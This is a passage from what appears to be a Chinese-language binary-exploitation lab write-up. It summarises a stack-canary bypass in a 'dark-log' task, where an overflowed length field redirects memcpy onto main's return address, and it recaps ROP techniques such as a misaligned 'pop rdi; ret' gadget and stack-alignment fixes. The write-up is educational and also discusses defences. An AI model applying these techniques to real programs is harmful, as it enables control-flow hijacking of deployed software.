2. **Canary 的正确定位**：它是“纵深防御”中的一层，能拦住“一路写到返回地址”的最朴素攻击，但挡不住“精确跳过”或“先泄露再重放”。因此它必须与 NX、ASLR、PIE 等一起使用。
3. **数据布局**：如（2）所述，让数组紧邻哨兵、让长度字段远离可写缓冲区，可以显著抬高利用门槛。

---

### 7.9 小结

- Canary 把“把返回地址覆盖掉”这条最直接的路径封死了：越过偏移 `0x118` 的写入会在 `ret` 之前被 `__stack_chk_fail` 拦截（实测 `SIGABRT`，`exit 134`）。
- 但 `dark-log` 的 `memcpy(f.logMsg + f.len, …)` 把**目的地址**交给了可被溢出改写的 `len`；令 `len = 0xc8`，128 字节的写入整体落在 `rbp+0x28`（`main` 的返回地址），**完全跳过两层 Canary**——这是本任务的核心技巧。
- 实测中 `main` 仍能正常打印 `Log saved.` 并通过自己的 Canary 校验，说明这次劫持“没有触发任何完整性检查”，也说明**只靠 Canary 无法阻止“精确偏移”型的越界写**。防御必须回到根因：安全的数据布局、有界的输入函数与严格的长度校验。

---

## 全篇总结：贯穿七项任务的系统安全脉络

回望从 `dark-calc` 到 `dark-calc-nx` 再到 `dark-log` 的全过程，七项任务看似彼此独立，实则由三条计算机系统主线紧紧串起：

1. **冯·诺依曼结构与变长编码的双面性**：任务一与任务四揭示了代码与数据在内存中的同源性及 x86-64 变长编码规律；这一底层特性既支撑了任务五在 `rwx` 栈上执行 11 字节机器码，又在任务六与任务七中催生了 `__libc_csu_init` 中 `41 5f → 5f` 错位解码 `pop rdi; ret` 的 ROP 技巧。
2. **System V ABI 16 字节栈对齐的四次现身**：任务三跳 `eval+0x80`（天然对齐）对比直跳 `system@plt`（失配崩溃）、任务五 `call rax` 天然对齐、任务六与任务七在 ROP 链中显式插入裸 `ret` 修正模 16 余数——同一条硬件/ABI 约束贯穿始终。
3. **单一机制皆有盲区，安全源于纵深防御**：NX 挡不住代码复用（ROP），栈 ASLR 挡不住非 PIE 代码段，Stack Canary 挡不住可控偏移的非连续写。唯有将安全编码（淘汰 `gets`、严格边界校验、合理数据布局）与现代编译/硬件防护（NX + PIE/ASLR + Canary + CET Shadow Stack）叠加，才能真正守住系统边界。
